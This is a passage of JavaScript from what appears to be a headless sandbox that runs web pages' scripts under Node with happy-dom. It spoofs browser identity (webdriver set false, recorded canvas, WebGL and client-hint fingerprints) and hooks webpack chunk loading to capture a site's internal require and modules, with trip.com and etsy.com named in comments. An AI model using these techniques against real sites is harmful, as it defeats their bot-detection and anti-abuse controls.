    if (tag === 'script' || tag === 'style') {
      const close = lower.indexOf('</' + tag, e + 1);
      tags.push({ tag, attrs, end: e + 1, close: close < 0 ? src.length : close });
      i = close < 0 ? src.length : close;
      continue;
    }
    tags.push({ tag, attrs, end: e + 1, close: -1 });
    i = e + 1;
  }
};
parseTags(spec.html || '');
const matches = (el, sel) => {
  sel = String(sel || '').trim();
  let m = sel.match(/^([a-zA-Z][-a-zA-Z0-9]*)$/);
  if (m) return el.tag === m[1].toLowerCase();
  m = sel.match(/^#([\w-]+)$/);
  if (m) return el.attrs.id === m[1];
  m = sel.match(/^(?:([a-zA-Z][-a-zA-Z0-9]*))?\[([\w:-]+)\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\]\s]*))\]$/);
  if (!m) return false;
  const want = m[3] !== undefined ? m[3] : m[4] !== undefined ? m[4] : m[5];
  return (!m[1] || el.tag === m[1].toLowerCase()) && el.attrs[m[2].toLowerCase()] === want;
};
const elementOf = (el) => {
  const src = spec.html || '';
  // A parsed element is an element to a page's own framework too: React's `createRoot` refuses anything whose
  // `nodeType` is not 1 (error #299), and the mount node is one of these.
  const out = { tagName: el.tag.toUpperCase(), nodeName: el.tag.toUpperCase(), nodeType: 1, id: el.attrs.id || '', attributes: el.attrs, getAttribute: (k) => (String(k).toLowerCase() in el.attrs ? el.attrs[String(k).toLowerCase()] : null), hasAttribute: (k) => String(k).toLowerCase() in el.attrs };
  for (const k of Object.keys(el.attrs)) out[k] = el.attrs[k];
  if ('value' in el.attrs) out.value = el.attrs.value;
  if ('content' in el.attrs) out.content = el.attrs.content;
  const close = el.close < 0 ? src.toLowerCase().indexOf('</' + el.tag, el.end) : el.close;
  out.textContent = close < 0 ? '' : src.slice(el.end, close).replace(/<[^>]*>/g, '');
  out.innerText = out.textContent;
  out.innerHTML = close < 0 ? '' : src.slice(el.end, close);
  // A tag script inserts its own script beside the first one of its kind (`n.parentNode.insertBefore`): a parsed
  // element has a parent that can take it, as a browser's document does. The inserted script is the page's own; the
  // harness's loader runs it when it is a harness node, and a third-party tag's no-op keeps the boot going.
  out.parentNode = out.parentNode || { insertBefore: (n) => n, appendChild: (n) => n, removeChild: (n) => n, replaceChild: (n) => n, childNodes: [], removeChildNode: noop };
  return Object.assign(out, dom(), out);
};
const q = (sel) => { const el = tags.find((t) => matches(t, sel)); return el ? elementOf(el) : null; };
const qa = (sel) => tags.filter((t) => matches(t, sel)).map(elementOf);
// What any node a page touches can do: a script it inserts, a node it removes, a listener it adds. A page's boot code
// appends its own `<script>` and would otherwise die on a stub that only looks like an element.
// A bundle's own loader: it builds a `<script>`, sets `src`, and appends it. A browser fetches and runs it; so does
// this, over the same line as its fetches, in the page's own context.
const runScript = async (node) => {
  const src = node && (node.src || node.getAttribute && node.getAttribute('src'));
  const text = node ? String(node.textContent != null ? node.textContent : (node.text != null ? node.text : '')) : '';
  if (!src && !text) return;
  try {
    if (src) {
      await doImport(src);
    } else {
      // A script the page's code writes itself (a JSONP-style boot, a module it builds): its text is the program.
      const body = text.replace(/\bimport\s*\(/g, '__ubImport(').replace(/\bimport\.meta\b/g, '__ubMeta');
      vm.runInContext(body, g, { filename: String(node.id || 'inline:script'), timeout: spec.scriptMs });
    }
    try { node.readyState = 'complete'; } catch (_) {}
    const load = { type: 'load', target: node };
    if (typeof node.onload === 'function') { try { node.onload(load); } catch (_) {} }
    // A real DOM's `dispatchEvent` wants its own Event; the page's loader may listen either way.
    try { node.dispatchEvent(new g.Event('load')); } catch (_) { try { node.dispatchEvent(load); } catch (__) {} }
  } catch (e) {
    if (typeof node.onerror === 'function') { try { node.onerror({ type: 'error', target: node, message: String((e && e.message) || e) }); } catch (_) {} }
  }
};
const inserted = (c) => {
  if (!c) return c;
  const tag = String(c.tagName || '').toUpperCase();
  if (tag === 'SCRIPT') { setTimeout(() => runScript(c), 0); return c; }
  // A stylesheet is a chunk of its own to a bundler, and the chunk's `load` is what the page waits on before it
  // renders the next thing. This sandbox loads no CSS, so the event is answered here (trip.com's flight list stopped on
  // `ChunkLoadError: Loading CSS chunk list-csr-gateway-flight-list failed`, 2026-11-11).
  if (tag === 'LINK' || tag === 'STYLE') {
    setTimeout(() => { try { if (typeof c.onload === 'function') c.onload({ type: 'load', target: c }); if (c.dispatchEvent) c.dispatchEvent({ type: 'load', target: c }); } catch (e) {} }, 0);
  }
  return c;
};
const textNode = (t) => ({ nodeType: 3, textContent: text(t), data: text(t) });
// An element the page creates holds a text child once its `innerHTML` is set: a CSS-in-JS library (goober, and the
// styled components built on it) appends a `<style>`, writes `innerHTML`, and keeps the CSS text on `firstChild.data`.
// Without the child that read is `undefined.data`, and the page stops there. `firstChild` is non-enumerable so a tag
// built from the page's markup keeps its own children rather than a copy of this getter's.
const withText = (o) => {
  // The document a node belongs to: a framework that builds nodes from a node (`ownerDocument.createElement`) finds
  // the page's document, as in a browser, instead of null.
  Object.defineProperty(o, 'ownerDocument', { configurable: true, get: () => (typeof g !== 'undefined' ? g.document : null) });
  Object.defineProperty(o, 'firstChild', {
    configurable: true,
    get() {
      const t = this.innerHTML != null && this.innerHTML !== '' ? String(this.innerHTML) : String(this.textContent || '');
      return textNode(t);
    },
  });
  // No `textContent` here: `elementOf` copies `dom()` over an element parsed from the page, and an empty default
  // would overwrite the block's own text (a JSON state block read by id came back empty).
  return o;
};
const dom = () => withText({
  style: {}, dataset: {}, setAttribute: noop, getAttribute: () => null, removeAttribute: noop, hasAttribute: () => false,
  appendChild: (c) => inserted(c), insertBefore: (c) => inserted(c), append: (c) => void inserted(c), prepend: noop, removeChild: (c) => c, remove: noop,
  addEventListener: noop, removeEventListener: noop, dispatchEvent: () => true,
  querySelector: (s) => q(s), querySelectorAll: (s) => qa(s), getElementsByTagName: (t) => qa(t),
  contains: () => false, cloneNode: () => el(), getBoundingClientRect: () => ({ top: 0, left: 0, width: 0, height: 0, bottom: 0, right: 0 }),
  children: [], childNodes: [], parentNode: null, focus: noop, click: noop, offsetWidth: 0, offsetHeight: 0,
});
const el = () => dom();
// A canvas is what the page's own code saw it draw: its output is the strings the walk's probe recorded, and a WebGL
// parameter answers what the browser answered. A producer that hashes the drawing gets the browser's hash back.
const webglOf = () => ({
  getParameter: (n) => (F.webgl && F.webgl[String(n)] !== undefined ? F.webgl[String(n)] : null),
  getExtension: () => null,
  getSupportedExtensions: () => [],
  getShaderPrecisionFormat: () => ({ precision: 23, rangeMin: 127, rangeMax: 127 }),
});
const ctx2d = () => ({
  fillRect: noop, fillText: noop, strokeText: noop, clearRect: noop, beginPath: noop, moveTo: noop, lineTo: noop, stroke: noop, fill: noop, arc: noop,
  measureText: (t) => ({ width: text(t).length * 7 }),
  getImageData: () => ({ data: new Uint8ClampedArray(F.pixels || []), width: (F.pixelsAt && F.pixelsAt[0]) || 0, height: (F.pixelsAt && F.pixelsAt[1]) || 0 }),
  createImageData: (w, h) => ({ data: new Uint8ClampedArray(w * h * 4), width: w, height: h }),
});
const canvasEl = () => {
  const c = el();
  c.width = 300; c.height = 150;
  c.getContext = (k) => (String(k).toLowerCase().indexOf('webgl') === 0 ? webglOf() : ctx2d());
  c.toDataURL = () => (F.canvas && F.canvas[0]) || 'data:,';
  c.toBlob = (f) => { try { f(null); } catch (_) {} };
  return c;
};
const create = (tag) => {
  const name = String(tag).toUpperCase();
  const e = String(tag).toLowerCase() === 'canvas' ? canvasEl() : el();
  e.tagName = name; e.nodeName = name; e.nodeType = 1;
  return e;
};
let g = {
  // The page's own console, forwarded only under debug: an app that catches its error still says why on its console,
  // and that is the one place a sandbox failure explains itself.
  console: (() => {
    const say = (tag) => (m) => { try { if (process.env.UNBROWSE_SIGN_DEBUG) process.stderr.write('[page ' + tag + '] ' + String(m) + '\n'); } catch (e) {} };
    return { log: noop, info: noop, debug: noop, warn: say('warn'), error: say('error') };
  })(),
  setTimeout: (f, ms) => setTimeout(f, Math.min(Number(ms) || 0, spec.settleMs)), clearTimeout, setInterval: () => 0, clearInterval: noop, queueMicrotask,
  URL, URLSearchParams, TextEncoder, TextDecoder, atob, btoa, process: { env: {}, nextTick: (f) => setTimeout(f, 0) },
  // The platform a bundle may reach for: a wasm module it compiles, an offscreen canvas it draws. Both are the real
  // runtime's (the engine's), not a stub: a producer that lives in wasm runs.
  WebAssembly,
  OffscreenCanvas: function (w, h) { const c = canvasEl(); if (w) c.width = w; if (h) c.height = h; return c; },
  // The browser's WebCrypto. The runtime's hashes (createHash/createHmac) and its Buffer, which a program written for
  // the standalone sandbox may call and the page's own code never does, join it once the context is made, as that
  // context's own (`installShims`).
  crypto: { getRandomValues: (a) => require('crypto').webcrypto.getRandomValues(a), randomUUID: () => require('crypto').randomUUID(), subtle: require('crypto').webcrypto.subtle },
  performance: { now: () => Date.now(), timeOrigin: Date.now() },
  location: loc(spec.pageUrl), document: { title: '', referrer: '', readyState: 'loading', location: loc(spec.pageUrl), dispatchEvent: (e) => { const l = listeners[e && e.type]; if (l) for (const f of l.slice()) { try { f(e); } catch (_) {} } return true; }, createElement: create, createTextNode: (t) => ({ nodeType: 3, textContent: text(t) }), createDocumentFragment: () => el(), head: q('head') || el(), body: q('body') || el(), documentElement: q('html') || el(), addEventListener: (t, f) => { (listeners[t] || (listeners[t] = [])).push(f); }, removeEventListener: noop, querySelector: q, querySelectorAll: qa,       getElementById: (id) => { const e = q('#' + id); if (lookups.length < 24) lookups.push([String(id), !!e, e ? String(e.textContent || '').length : -1]); return e; }, getElementsByTagName: (t) => qa(t), getElementsByName: (n) => qa('[name="' + n + '"]'), scripts: tags.filter((t) => t.tag === 'script').map(elementOf), cookie: spec.cookies || '', writes: [],
    // The implementation a page's code asks the document for (`new DOMImplementation().createHTMLDocument`): a
    // document of its own, so a script that builds one to parse or to measure finds something that behaves.
    implementation: { createHTMLDocument: (t) => ({ title: t || '', body: el(), documentElement: el(), querySelector: q, querySelectorAll: qa, createElement: create }) } },
  navigator: { userAgent: F.ua || spec.userAgent || 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36', language: F.lang || 'en-SG', languages: F.langs || ['en-SG', 'en'], platform: F.platform || 'MacIntel', vendor: F.vendor || 'Google Inc.', webdriver: false, cookieEnabled: true, hardwareConcurrency: F.cores || 8, maxTouchPoints: F.touch || 0, plugins: [], mimeTypes: [], connection: { effectiveType: '4g', rtt: 50, downlink: 10 },
    // The client hints the browser reported: a producer that reads the platform or the brand list from the high-
    // entropy API gets the walk's own answer, not a made-up one.
    userAgentData: (function () {
      const d = F.uaData || {};
      const brands = d.brands || [];
      const mobile = !!d.mobile;
      const platform = d.platform || F.platform || 'macOS';
      return { brands, mobile, platform, getHighEntropyValues: async () => ({ brands, mobile, platform, architecture: F.arch || 'x86', bitness: F.bitness || '64', model: '', platformVersion: F.platformVersion || '15.0.0', uaFullVersion: (F.ua || '').split('Chrome/')[1] || '', fullVersionList: brands }) };
    })() },
  screen: { width: (F.screen && F.screen.width) || 1920, height: (F.screen && F.screen.height) || 1080, availWidth: (F.screen && F.screen.availWidth) || 1920, availHeight: (F.screen && F.screen.availHeight) || 1055, colorDepth: (F.screen && F.screen.colorDepth) || 24, pixelDepth: (F.screen && F.screen.pixelDepth) || 24 },
  innerWidth: 1280, innerHeight: 720, outerWidth: 1280, outerHeight: 800, devicePixelRatio: F.dpr || 2, screenX: 0, screenY: 0,
  chrome: { runtime: {}, loadTimes: noop, csi: noop, app: { isInstalled: false } },
  history: { length: 1, state: null, pushState: noop, replaceState: noop, back: noop, forward: noop, go: noop },
  localStorage: store(spec.localStorage), sessionStorage: store(spec.sessionStorage),
  // The web storage interface itself: a bundle feature-detects it (`typeof Storage !== 'undefined'`) and reaches its
  // `prototype`; the stores above are the page's own, read back from the walk.
  Storage: function Storage() {},
  fetch: doFetch,
  XMLHttpRequest: XHR,
  addEventListener: (t, f) => { (listeners[t] || (listeners[t] = [])).push(f); },
  removeEventListener: (t, f) => { const l = listeners[t]; if (l) { const i = l.indexOf(f); if (i >= 0) l.splice(i, 1); } },
  dispatchEvent: (e) => { const l = listeners[e && e.type]; if (l) for (const f of l.slice()) { try { f(e); } catch (_) {} } return true; },
  requestAnimationFrame: (f) => setTimeout(() => f(Date.now()), 16), cancelAnimationFrame: noop,
  requestIdleCallback: (f) => setTimeout(() => f({ timeRemaining: () => 50, didTimeout: false }), 1), cancelIdleCallback: noop,
  // What a page's code measures and watches: a computed style, an observer it starts. A stub that answers '' keeps the
  // code running; the values that matter are the ones the page records in its own state, which the sandbox carries.
  getComputedStyle: () => ({ getPropertyValue: () => '', ...{} }),
  // The platform's own data types come from the runtime: a bundle builds a Blob, a FormData, a Request, and reads
  // them the way a browser would.
  Blob, File: typeof File === 'function' ? File : undefined, FormData, Headers, Request, Response, AbortController,
  // An image the page's code waits on: the address it was given, and the event it expects (a check that an image
  // loads is answered as loads, the walk having seen it load).
  Image: function (w, h) { const i = el(); i.width = w || 0; i.height = h || 0; i.complete = true; i.naturalWidth = w || 0; i.naturalHeight = h || 0;
    try { setTimeout(() => { if (typeof i.onload === 'function') i.onload({ type: 'load', target: i }); }, 0); } catch (e) {}
    return i; },
  Audio: function (src) { const a = el(); a.src = src || ''; a.play = () => Promise.resolve(); a.pause = noop; return a; },
  Event: function (t, o) { Object.assign(this, { type: t }, o || {}); },
  CustomEvent: function (t, o) { Object.assign(this, { type: t, detail: (o || {}).detail }, o || {}); },
  EventTarget: function () {},
  Node: function () {}, Element: function () {}, HTMLElement: function () {},
  // The element and event interfaces a page's own framework checks a node with (`t instanceof window.HTMLIFrameElement`,
  // `e instanceof MouseEvent`). Each is the constructor its name promises: a value that is not one is not, and the
  // code that only branches on the answer runs instead of stopping on a name that is not there.
  ...[
    'HTMLIFrameElement', 'HTMLCanvasElement', 'HTMLInputElement', 'HTMLTextAreaElement', 'HTMLSelectElement',
    'HTMLFormElement', 'HTMLScriptElement', 'HTMLStyleElement', 'HTMLLinkElement', 'HTMLMetaElement', 'HTMLDivElement',
    'HTMLSpanElement', 'HTMLAnchorElement', 'HTMLButtonElement', 'HTMLImageElement', 'HTMLVideoElement',
    'HTMLAudioElement', 'HTMLBodyElement', 'HTMLHeadElement', 'HTMLHtmlElement', 'HTMLTableElement',
    'HTMLTemplateElement', 'HTMLUnknownElement', 'SVGElement', 'ShadowRoot', 'Document', 'HTMLDocument',
    'CanvasRenderingContext2D', 'WebGLRenderingContext', 'AudioContext', 'OfflineAudioContext',
    'DocumentFragment', 'Text', 'Comment', 'CharacterData', 'NodeList', 'HTMLCollection', 'Window', 'Location',
    'History', 'MessagePort', 'AbortSignal', 'DOMException', 'MouseEvent', 'KeyboardEvent',
    'PointerEvent', 'TouchEvent', 'InputEvent', 'UIEvent', 'FocusEvent', 'WheelEvent', 'AnimationEvent',
    'TransitionEvent', 'CompositionEvent', 'DragEvent', 'ClipboardEvent', 'ErrorEvent', 'ProgressEvent',
    'PerformanceEntry', 'IntersectionObserverEntry', 'ResizeObserverEntry', 'TaskAttributionTiming',
  ].reduce((o, n) => { const f = function () {}; Object.defineProperty(f, 'name', { value: n }); o[n] = f; return o; }, {}),
  // Two ports that hand a message to the other's `onmessage` on the next turn, the way a browser does: a scheduler
  // (React's) builds one and waits on `port1.onmessage`, and a stub without ports stops the page there.
  MessageChannel: function () {
    const after = (f, m) => setTimeout(() => { if (typeof f === 'function') f({ data: m }); }, 0);
    const a = { onmessage: null, postMessage: (m) => after(b.onmessage, m) };
    const b = { onmessage: null, postMessage: (m) => after(a.onmessage, m) };
    this.port1 = a; this.port2 = b;
  },
  MutationObserver: function () { this.observe = noop; this.disconnect = noop; this.takeRecords = () => []; },
  IntersectionObserver: function (f) { this.observe = (e) => { try { f([{ target: e, isIntersecting: true, intersectionRatio: 1 }]); } catch (_) {} }; this.unobserve = noop; this.disconnect = noop; this.takeRecords = () => []; },
  ResizeObserver: function () { this.observe = noop; this.unobserve = noop; this.disconnect = noop; },
  PerformanceObserver: function () { this.observe = noop; this.disconnect = noop; this.takeRecords = () => []; },
  matchMedia: () => ({ matches: false, addListener: noop, removeListener: noop, addEventListener: noop, removeEventListener: noop }),
};
g.window = g; g.self = g; g.globalThis = g; g.top = g; g.parent = g; g.frames = g; g.document.defaultView = g;
if (HD) {
  try {
    // The DOM only: this harness runs the page's scripts itself, so happy-dom must not evaluate or fetch any.
    const w = new HD.Window({ url: spec.pageUrl, settings: { enableJavaScriptEvaluation: false, disableJavaScriptFileLoading: true, disableCSSFileLoading: true } });
    w.document.write(spec.html || '');
    if (process.env.UNBROWSE_SIGN_DEBUG) {
      // A page that empties its own document takes the markup away from every script that comes after it; the count is
      // what tells that apart from a page that never got the markup.
      try {
        const b = () => (w.document.body && w.document.body.children && w.document.body.children.length) || 0;
        process.stderr.write('[doc] wrote html, body=' + b() + '\n');
      } catch (e) {}
    }
    w.fetch = g.fetch;
    w.XMLHttpRequest = g.XMLHttpRequest;
    const nav = w.navigator;
    const navProps = { userAgent: F.ua || nav.userAgent, language: F.lang || nav.language, languages: F.langs || nav.languages, platform: F.platform || nav.platform, vendor: F.vendor || nav.vendor, hardwareConcurrency: F.cores || nav.hardwareConcurrency, maxTouchPoints: F.touch || nav.maxTouchPoints };
    for (const k of Object.keys(navProps)) { try { Object.defineProperty(nav, k, { configurable: true, get: () => navProps[k] }); } catch (e) {} }
    for (const k of ['width', 'height', 'availWidth', 'availHeight', 'colorDepth', 'pixelDepth']) {
      const v = F.screen && F.screen[k];
      if (v !== undefined) { try { Object.defineProperty(w.screen, k, { configurable: true, get: () => v }); } catch (e) {} }
    }
    for (const k of Object.keys(spec.localStorage || {})) { try { w.localStorage.setItem(k, spec.localStorage[k]); } catch (e) {} }
    for (const k of Object.keys(spec.sessionStorage || {})) { try { w.sessionStorage.setItem(k, spec.sessionStorage[k]); } catch (e) {} }
    if (spec.cookies) { try { w.document.cookie = spec.cookies; } catch (e) {} }
    // The harness's own capabilities (recording fetch/XHR, hashes, timers, our console) go onto the real window; the
    // page's scripts and bare globals then share one global object, as in a browser.
    for (const k of Object.keys(g)) {
      if (!(k in w)) { try { w[k] = g[k]; } catch (e) {} }
    }
    // A DOM library's observers are registered and never fire: no visibility change, no intersection, ever. A page that
    // renders on intersection — islands, a lazy list, a results card below the fold — then never renders, and its data
    // layer never fetches (Etsy's search hydrates every island on an IntersectionObserver). This sandbox's page is
    // visible, focused and scrolled, so the harness's observers, which answer, go on the real window.
    for (const k of ['IntersectionObserver', 'ResizeObserver', 'MutationObserver', 'PerformanceObserver']) {
      if (g[k]) { try { w[k] = g[k]; } catch (e) {} }
    }
    w.crypto = g.crypto; w.console = g.console;
    // happy-dom is the DOM here, never a second loader. Its own script loader starts a fetch for every script the
    // page's code inserts and fires `error` on it, which a webpack chunk reads as a failed load before this harness's
    // own load can land ("Loading chunk failed"). So a script the page's code creates is a harness node: the page sets
    // properties on it, appending it runs it over this harness's line in this same context, and happy-dom never sees a
    // source, so it never fetches one.
    const kick = (node) => {
      try {
        const tag = String((node && node.tagName) || '').toUpperCase();
        if (tag === 'SCRIPT' && !node.__ub_loaded) {
          node.__ub_loaded = true;
          setTimeout(() => runScript(node), 0);
          return;
        }
        // A stylesheet the page inserts is a chunk of its own to a bundler, and the chunk's `load` is what the app
        // waits on before it renders the next thing. This sandbox loads no CSS, so the event is answered here, with a
        // sheet to read: unanswered, the page aborts on a CSS chunk it believes failed (trip.com's flight list:
        // `ChunkLoadError: Loading CSS chunk list-csr-gateway-flight-list failed`, 2026-11-11).
        if ((tag === 'LINK' || tag === 'STYLE') && !node.__ub_style) {
          node.__ub_style = true;
          try {
            if (tag === 'LINK' && !node.sheet) {
              Object.defineProperty(node, 'sheet', { configurable: true, get: () => ({ cssRules: [], insertRule() { return 0; }, deleteRule() {}, disabled: false }) });
            }
          } catch (e) {}
          setTimeout(() => {
            try {
              if (typeof node.onload === 'function') node.onload({ type: 'load', target: node });
              if (node.dispatchEvent) node.dispatchEvent({ type: 'load', target: node });
            } catch (e) {}
          }, 0);
        }
      } catch (e) {}
    };
    const scriptNode = () => {
      const attrs = new Map();
      const listeners = {};
      const node = {
        __ub_script: true, tagName: 'SCRIPT', nodeName: 'SCRIPT', nodeType: 1, readyState: 'loading',
        async: false, defer: false, type: 'text/javascript', charset: '', nonce: '', crossOrigin: null,
        integrity: '', referrerPolicy: '', noModule: false, textContent: '', text: '', innerHTML: '',
        parentNode: null, ownerDocument: w.document, isConnected: false,
        setAttribute(n, v) { const k = String(n).toLowerCase(); if (k === 'src') { this.src = v; return; } attrs.set(k, String(v)); },
        getAttribute(n) { const k = String(n).toLowerCase(); if (k === 'src') return this._src || null; return attrs.has(k) ? attrs.get(k) : null; },
        removeAttribute(n) { const k = String(n).toLowerCase(); if (k === 'src') this._src = ''; else attrs.delete(k); },
        hasAttribute(n) { const k = String(n).toLowerCase(); return k === 'src' ? !!this._src : attrs.has(k); },
        addEventListener(t, f) { (listeners[t] || (listeners[t] = [])).push(f); },
        removeEventListener(t, f) { const l = listeners[t]; if (l) { const i = l.indexOf(f); if (i >= 0) l.splice(i, 1); } },
        dispatchEvent(ev) { const l = listeners[ev && ev.type]; if (l) for (const f of l.slice()) { try { f(ev); } catch (e) {} } return true; },
        remove() { const p = this.parentNode; this.parentNode = null; this.isConnected = false; if (p && p.removeChild) { try { p.removeChild(this); } catch (e) {} } },
        cloneNode() { return scriptNode(); },
      };
      Object.defineProperty(node, 'src', {
        configurable: true,
        get() { return this._src || ''; },
        set(v) { const s = String(v == null ? '' : v); try { this._src = new URL(s, spec.pageUrl).href; } catch (e) { this._src = s; } kick(node); },
      });
      return node;
    };
    // The page's code creates its script tags through the document: hand it a harness node, not a happy-dom element.
    // `createElement` sits on the document's own class, which is not the `Document` the window exports; find the
    // prototype that owns it rather than assume.
    try {
      let p = w.document;
      while (p) {
        const d = Object.getOwnPropertyDescriptor(p, 'createElement');
        if (d && typeof d.value === 'function') {
          const make = d.value;
          Object.defineProperty(p, 'createElement', {
            configurable: true, writable: true,
            value: function (tag, opts) {
              if (String(tag).toLowerCase() === 'script') return scriptNode();
              return make.call(this, tag, opts);
            },
          });
          break;
        }
        p = Object.getPrototypeOf(p);
      }
    } catch (e) {}
    for (const proto of [w.Node && w.Node.prototype, w.HTMLElement && w.HTMLElement.prototype]) {
      if (!proto || !proto.appendChild) continue;
      const append = proto.appendChild;
      proto.appendChild = function (child) {
        if (child && child.__ub_script) { child.parentNode = this; child.isConnected = true; kick(child); return child; }
        const r = append.call(this, child); kick(child); return r;
      };
      if (proto.insertBefore) {
        const insert = proto.insertBefore;
        proto.insertBefore = function (child, ref) {
          if (child && child.__ub_script) { child.parentNode = this; child.isConnected = true; kick(child); return child; }
          const r = insert.call(this, child, ref); kick(child); return r;
        };
      }
    }
    w.window = w; w.self = w; w.globalThis = w; w.top = w; w.parent = w; w.frames = w;
    w.document.defaultView = w;
    g = w;
  } catch (e) { errors += 1; if (errs.length < 8) errs.push('dom: ' + String((e && e.message) || e)); }
}
g.Storage.prototype = { getItem: () => null, setItem: noop, removeItem: noop, clear: noop, key: () => null, length: 0 };
// The DOM constructors a page's polyfills feature-detect (`DOMTokenList.prototype.@@iterator`, `AbortController`, a
// stream): happy-dom has the ones it uses, Node has the platform ones, and a missing name is at least a constructor
// with a prototype, so the polyfill installs instead of throwing before the page's own scripts run.
for (const name of ['DOMTokenList', 'AbortController', 'AbortSignal', 'Headers', 'Request', 'Response', 'FormData', 'Blob', 'File', 'DOMParser', 'XMLSerializer', 'URL', 'URLSearchParams', 'TextEncoder', 'TextDecoder', 'ReadableStream', 'WritableStream', 'TransformStream', 'EventTarget', 'CustomEvent', 'Event', 'DOMException']) {
  try { if (typeof g[name] === 'undefined') g[name] = typeof globalThis !== 'undefined' && globalThis[name] ? globalThis[name] : function () {}; } catch (e) {}
}
// A DOM library may have the object and not the constructor that names it: happy-dom 21 answers
// `document.implementation` and leaves `DOMImplementation` undefined, and a page's consent or polyfill script that
// asks `new DOMImplementation()` throws "DOMImplementation is not defined" — which aborts the script before the page's
// own module graph does anything (etsy.com's airgap.js, 2026-11-11). The document's own implementation answers, so the
// constructor is the instance's own, with its prototype.
try {
  if (typeof g.DOMImplementation === 'undefined' && g.document && g.document.implementation) {
    const impl = g.document.implementation;
    const DOMImplementation = function DOMImplementation() { return impl; };
    DOMImplementation.prototype = Object.getPrototypeOf(impl) || Object.prototype;
    g.DOMImplementation = DOMImplementation;
  }
} catch (e) {}
// A vendor script that reads a DOM property through its descriptor — `Object.getOwnPropertyDescriptor(Document.prototype,
// 'implementation').get`, which is how a consent SDK wraps the property — assumes it is on the prototype it names. A
// library may hold the getter on an *ancestor* instead (happy-dom answers `implementation`, `readyState`, `cookie`,
// `defaultView` and `currentScript` from `Document.prototype`, while the document's own prototype is
// `HTMLDocument.prototype`), so the read finds `undefined` and the script throws before the page's own modules run
// (etsy.com's airgap.js reads them this way, and Node's `ownerDocument` the same). Every prototype the document and an
// element are made of gets its ancestors' descriptors as its own, each still answered by the ancestor's getter, so the
// values stay live rather than snapshot.
try {
  const doc = g.document;
  const impl = doc && doc.implementation;
  const put = (proto, name, value) => {
    if (!proto || Object.getOwnPropertyDescriptor(proto, name)) return;
    Object.defineProperty(proto, name, { configurable: true, enumerable: true, get: () => value });
  };
  put(g.Document && g.Document.prototype, 'implementation', impl || { createHTMLDocument: (t) => ({ title: t || '', createElement: create }) });
  put(g.Document && g.Document.prototype, 'cookie', String((doc && doc.cookie) || spec.cookies || ''));
  const protos = new Set();
  const el = doc && doc.createElement ? doc.createElement('div') : null;
  for (const start of [doc, el]) {
    for (let o = start && Object.getPrototypeOf(start); o && o !== Object.prototype; o = Object.getPrototypeOf(o)) protos.add(o);
  }
  for (const proto of protos) {
    for (let up = Object.getPrototypeOf(proto); up && up !== Object.prototype; up = Object.getPrototypeOf(up)) {
      for (const name of Object.getOwnPropertyNames(up)) {
        if (name === 'constructor' || Object.getOwnPropertyDescriptor(proto, name)) continue;
        const d = Object.getOwnPropertyDescriptor(up, name);
        try {
          if (d.get || d.set) {
            // Both halves: a property the page may write (`element.innerHTML = …`) must stay writable, or the page's own
            // code throws on a descriptor this harness made.
            Object.defineProperty(proto, name, {
              configurable: true,
              enumerable: d.enumerable,
              get: d.get && function () { return d.get.call(this); },
              set: d.set && function (v) { return d.set.call(this, v); },
            });
          } else if (d.value !== undefined) {
            Object.defineProperty(proto, name, { configurable: true, enumerable: d.enumerable, get: () => d.value });
          }
        } catch (e) {}
      }
    }
  }
} catch (e) {}
try { g.ReadableStream = ReadableStream; g.TextDecoder = TextDecoder; g.TextEncoder = TextEncoder; } catch (e) {}
g.__ubImport = doImport; g.__ubMeta = { url: spec.pageUrl };
g.Worker = UbWorker; g.SharedWorker = UbWorker;
nudge(g.document);
// A bundle keeps its module graph behind a closure, but a chunk's push hands it out: webpack replaces the chunk
// array's `push` with a callback, and every factory it copies is called with `(module, exports, require)`. Watching
// that push (any global array whose `push` is not the array's own) gives the harness each chunk's module ids, their
// factories, and — through a probe payload with an executor — the runtime's own `require`. No site is named.
const has = (o, k) => Object.prototype.hasOwnProperty.call(o, k);
// A chunk payload is one argument: `[[chunkNames], {moduleId: factory}]`. The same array may also carry an app's own
// events (a metric, a status), so only a payload of that shape is a chunk.
const chunkOf = (entry) => {
  const ids = Array.isArray(entry) && Array.isArray(entry[0]) ? entry[0] : null;
  const mods = ids && entry[1] && typeof entry[1] === 'object' && !Array.isArray(entry[1]) ? entry[1] : null;
  return mods ? { ids, mods } : null;
};
const captureRequire = (arr, push) => {
  if (arr.__ub_require) return;
  // The runtime's `require` is handed to a chunk's executor. A chunk id it has not installed makes its callback take
  // the branch that calls one, so a probe payload captures the runtime this array belongs to.
  try { push.call(arr, [['__ub_probe__'], {}, function (r) { arr.__ub_require = r; }]); } catch (e) {}
};
const recordChunk = (arr, ids, mods) => {
  (arr.__ub_chunks || (arr.__ub_chunks = [])).push({ names: ids.map((x) => String(x)), ids: Object.keys(mods) });
  if (process.env.UNBROWSE_SIGN_DEBUG) { try { process.stderr.write('[mods] ' + ids.map(String).join(',') + ': ' + Object.keys(mods).length + ' modules\n'); } catch (e) {} }
  for (const id of Object.keys(mods)) {
    const f = mods[id];
    if (typeof f !== 'function') continue;
    const wrapped = function (module, exports, require) { return f.call(this, module, exports, require); };
    wrapped.__ub_wrapped = true;
    wrapped.__ub_src = String(f);
    mods[id] = wrapped;
  }
};
const watchChunks = () => {
  try {
    for (const k of Object.keys(g)) {
      let arr;
      try { arr = g[k]; } catch (e) { continue; }
      if (!Array.isArray(arr) || !arr.push || arr.__ub_watched) continue;
      // A webpack runtime replaces the chunk array's push with its own callback; an ordinary array still has the
      // built-in. That difference is the seam, whatever the site names the array.
      if (arr.push === Array.prototype.push) continue;
      arr.__ub_watched = true;
      arr.__ub_name = k;
      const push = arr.push;
      arr.push = function () {
        try {
          const chunk = chunkOf(arguments[0]);
          if (!chunk) return push.apply(this, arguments);
          captureRequire(arr, push);
          recordChunk(arr, chunk.ids, chunk.mods);
        } catch (e) {}
        return push.apply(this, arguments);
      };
      // A runtime that creates its array and pushes its first chunk in the same script is watched after that push:
      // read what the array already holds. Only a real chunk array is probed, so an app's own event array is untouched.
      const existing = Array.prototype.slice.call(arr).map(chunkOf).filter(Boolean);
      if (existing.length) {
        captureRequire(arr, push);
        for (const c of existing) recordChunk(arr, c.ids, c.mods);
      }
    }
  } catch (e) {}
};
watchChunks();
// The page runs its scripts in document order, and its own inline ones first: the config a bundle reads
// (`window._white_config`, `__NEXT_DATA__`, a boot flag) is written by a `<script>` in the page, not by a bundle. A
// script the page's cap cut in half is not a script, so it is not run.
